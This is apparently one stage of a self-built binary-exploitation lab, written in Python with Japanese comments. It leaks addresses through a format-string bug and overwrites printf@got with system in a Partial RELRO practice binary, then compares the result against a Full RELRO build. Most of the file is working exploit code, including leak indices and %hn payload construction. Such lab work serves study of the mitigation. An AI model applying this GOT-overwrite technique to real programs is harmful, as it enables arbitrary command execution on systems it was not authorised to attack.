"""exploit_fmt_lazy.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""部分 RELRO の GOT を書式文字列で書き換える（x64 / qemu 越し）。

題材は `hello_fmt_lazy`（`hello_fmt.c` を `-Wl,-z,relro,-z,lazy` でビルドしただけ）。
`hello_fmt` は Full RELRO なので GOT は起動時に読み取り専用になり、Lv5 はカナリアを
leak して戻り先を奪う経路しか無かった。Partial RELRO だと `printf@got` が書き込み可能な
まま残るので、そこを `system` に差し替えられる。次の `printf(buf)` が `system(buf)` に
なって、入力がそのままコマンドとして走る。

## リーク（実測したインデックス）

x86_64 では可変長引数の 1〜5 番がレジスタ、6 番からスタック。この題材では
`buf` の先頭がちょうど 6 番なので、`buf` のオフセット `off` は `6 + off/8` 番に対応する。

    %39$p  カナリア（buf+264。今回は使わない）
    %41$p  libc の戻り先（libc base + 0x2a601）
    %45$p  main のアドレス（PIE base + main のオフセット）

## 書き込み

`system` は `0x..e913_d7xx_xxxx` のような 6 バイト値なので、下位から 2 バイトずつ
`%hn` で 4 回書く。ポインタは書式文字列の後ろに 8 バイト境界で並べる。アドレスは
上位に `0x00` を含むが、**引数は書式文字列の解析ではなくスタックから読まれる**ので、
`0x00` で書式が終わってもその後ろのポインタは引数として生きている（書式指定子は
すべて `0x00` より前に置く）。

`scanf("%s")` は空白文字で切れるので、ペイロードに `0x09〜0x0d` と `0x20` が
混ざったら（ASLR 次第で混ざる）プロセスを作り直す。

成功の判定は、書き換え後の `printf("id")` が `system("id")` として走り、その出力に
`uid=` が出ること。ペイロード自身の echo では判定しない。
"""





BIN = "hello_fmt_lazy"
CANARY_IDX = 39          # buf+264
RET_IDX = 41             # buf+280
MAIN_IDX = 45            # PIE + main
BUF_IDX = 6              # buf+0
# %41$ の値 - libc base。以前は 0x2A601 を定数で持っていたが、cross の libc 専用の値なので
# 実行時に1回だけ較正する（CI のネイティブ x64 では別の値になる）。
WS = set(b"\t\n\x0b\x0c\r ")


PTR_OFF = 96                                   # ポインタ領域の先頭（8 バイト境界）


def make_payload(got, value):
    """got に value を %hn 4 回で書く。ポインタ 4 本は buf+96 に 8 バイトずつ置く。

    組み立ては fmtpayload に一本化してある（同じコードを段階ごとに写経して
    `%0c` のカウンタずれを2回踏んだため。tests/test_fmtpayload.py が回帰を見る）。
    """
    addrs = [got + 2 * i for i in range(4)]
    first_index = BUF_IDX + PTR_OFF // 8          # buf+96 は 18 番目の引数
    return fmtpayload.build_payload(value, addrs, first_index, ptr_offset=PTR_OFF)


def control_full_relro(ret_off):
    """対照: Full RELRO 版（hello_fmt）に同じペイロードを撃つ。

    GOT が読み取り専用なので `%hn` の書き込みが SIGSEGV になり、シェルは取れないはず。
    「Partial RELRO だから通った」を、1フラグ違いのビルドとの比較で示すための実行。
    成功条件は「書けないこと」= uid= が出ないこと。
    """
    elf = ELF(__import__("x64qemu").binary("hello_fmt"), checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)

    for attempt in range(1, 11):
        io = spawn("hello_fmt", no_aslr=False)
        io.sendline(f"%{RET_IDX}$p.%{MAIN_IDX}$p".encode())
        line = io.recvline(timeout=5).decode(errors="replace").strip()
        try:
            ret_v, main_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue
        pie = main_v - elf.symbols["main"]
        libc_base = ret_v - ret_off
        if pie & 0xFFF or libc_base & 0xFFF or pie < 0x1000 or libc_base < 0x1000:
            io.close()
            continue

        got = pie + elf.got["printf"]
        payload = make_payload(got, libc_base + libc.symbols["system"])
        if len(payload) > 256 or any(b in WS for b in payload):
            io.close()
            continue

        # Full RELRO では %hn の書き込みで落ちるので、echo を待たずに EOF になるのが正常。
        # 例外をそのまま上げると「対照が失敗した」ではなく「スクリプトが落ちた」になる。
        out, rc = "", None
        try:
            io.sendline(payload)
            io.recvline(timeout=5)
            io.sendline(b"id")
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            rc = io.poll()
        except (EOFError, BrokenPipeError):
            rc = io.poll()
        finally:
            io.close()

        blocked = "uid=" not in out
        print(f"[対照] full RELRO に同じペイロード: rc={rc} シェル取得={'した' if not blocked else 'しない'}")
        if blocked:
            print("CONTROL_FULL_RELRO_BLOCKS_WRITE")
            return True
    print("[対照] 条件が揃わなかった")
    return False


def main():
    elf = ELF(__import__("x64qemu").binary(BIN), checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    ret_off = libc_ret_offset(RET_IDX)
    if ret_off is None:
        print("libc の戻り先オフセットを較正できなかった")
        return 1
    print(f"libc の戻り先オフセット = {ret_off:#x}（手元の libc で実測）")

    for attempt in range(1, 31):
        io = spawn(BIN, no_aslr=False)
        io.sendline(f"%{RET_IDX}$p.%{MAIN_IDX}$p".encode())
        line = io.recvline(timeout=5).decode(errors="replace").strip()
        try:
            ret_v, main_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue

        pie = main_v - elf.symbols["main"]
        libc_base = ret_v - ret_off
        if pie & 0xFFF or libc_base & 0xFFF or pie < 0x1000 or libc_base < 0x1000:
            io.close()
            continue

        got = pie + elf.got["printf"]
        system = libc_base + libc.symbols["system"]
        payload = make_payload(got, system)
        if len(payload) > 256 or any(b in WS for b in payload):
            io.close()
            continue                      # 空白バイトは scanf("%s") が切るのでやり直し

        print(f"pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} system={system:#x} "
              f"(attempt {attempt}, payload={len(payload)}B)")
        io.sendline(payload)              # ここで printf@got が system になる
        io.recvline(timeout=5)            # 書き込み自体の echo（まだ printf）
        io.sendline(b"id")                # 次の printf("id") は system("id")
        io.shutdown("send")
        out = io.recvall(timeout=5)
        io.close()

        text = out.decode(errors="replace")
        if "uid=" in text:
            print(stage_marker(15))
            print(text.strip()[-300:])
            # 対照実験: 同じペイロードが Full RELRO 版では通らないことまで確かめる
            return 0 if control_full_relro(ret_off) else 1
        print(f"失敗（attempt {attempt}）: {text.strip()[-200:]}")
    print("失敗: 30 回とも条件が揃わなかった")
    return 1


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
